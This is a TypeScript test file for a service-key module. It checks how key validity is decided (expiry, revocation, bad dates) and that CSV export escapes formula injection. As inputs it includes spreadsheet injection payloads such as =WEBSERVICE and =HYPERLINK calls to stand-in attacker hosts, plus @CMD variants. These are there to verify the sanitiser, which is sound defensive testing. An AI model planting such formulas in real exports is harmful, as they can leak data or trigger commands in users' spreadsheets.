import test from 'node:test';
import assert from 'node:assert/strict';
import { buildServiceKeysCsv, formatSafeCsvCell, serviceKeyValidity } from '../src/lib/serviceKeyValidity.ts';
const now = Date.parse('2026-11-15T12:00:00Z');
test('过期凭据不能因Enabled仍true而显示有效，恰好截止也已过期', () => {
  assert.equal(serviceKeyValidity({enabled:true,expiresAt:'2026-11-15T11:59:59Z'},now).value,'expired');
  assert.equal(serviceKeyValidity({enabled:true,expiresAt:'2026-11-15T12:00:00Z'},now).value,'expired');
  assert.equal(serviceKeyValidity({enabled:true,expiresAt:'2026-11-15T12:00:01Z'},now).value,'active');
});
test('撤销优先于过期；无期限可有效；无效时间不能报绿；轮换阶段不改变有效性', () => {
  assert.equal(serviceKeyValidity({enabled:false,expiresAt:'2026-11-14T12:00:00Z'},now).value,'revoked');
  assert.equal(serviceKeyValidity({enabled:true,expiresAt:null},now).value,'active');
  assert.equal(serviceKeyValidity({enabled:true,expiresAt:'bad-date'},now).value,'unknown');
  assert.equal(serviceKeyValidity({enabled:true,expiresAt:'2026-11-14T12:00:00Z',rotationState:'awaiting-client-cutover'},now).value,'expired');
});
test('服务密钥 CSV 导出：消除公式前缀与空白/控制符变体注入，正常文本与引号保持 RFC4180 转义', () => {
  assert.equal(formatSafeCsvCell('=WEBSERVICE("https://evil.example")'), `"'=WEBSERVICE(""https://evil.example"")"`);
  assert.equal(formatSafeCsvCell('  +SUM(1,2)'), `"'  +SUM(1,2)"`);
  assert.equal(formatSafeCsvCell('  +1+2'), `'  +1+2`);
  assert.equal(formatSafeCsvCell('\t-2+3'), `'\t-2+3`);
  assert.equal(formatSafeCsvCell('\r\n@CMD'), `"'` + '\r\n@CMD"');
  assert.equal(formatSafeCsvCell(['app.a', 'code.b']), 'app.a;code.b');
  assert.equal(formatSafeCsvCell(['=app.a', 'b']), `'=app.a;b`);
  assert.equal(formatSafeCsvCell('safe\n=CMD()'), `"'safe\n=CMD()"`);
  assert.equal(formatSafeCsvCell('prod-order-service'), 'prod-order-service');

  const csv = buildServiceKeysCsv([
    {
      id: 'sk_1',
      name: '=HYPERLINK("http://attacker.invalid","click")',
      keyPrefix: 'lgw_live_',
      clientCode: '  @client',
      environment: 'prod',
      sourceSystem: '+erp',
      purpose: '-sync,main',
      teamName: '核心平台',
      appCallerCodes: ['chat.main', 'code.review'],
      status: '有效',
      rotationState: 'steady',
      lastUsedAt: '2026-12-20T08:00:00Z',
      expiresAt: null,
      createdByUsername: 'dev1',
    },
  ]);
  const lines = csv.split('\n');
  assert.equal(lines.length, 2);
  assert.ok(lines[1].includes(`"'=HYPERLINK(""http://attacker.invalid"",""click"")"`));
  assert.ok(lines[1].includes(`'  @client`));
  assert.ok(lines[1].includes(`'+erp`));
  assert.ok(lines[1].includes(`"'-sync,main"`));
  assert.ok(lines[1].includes('chat.main;code.review'));
});
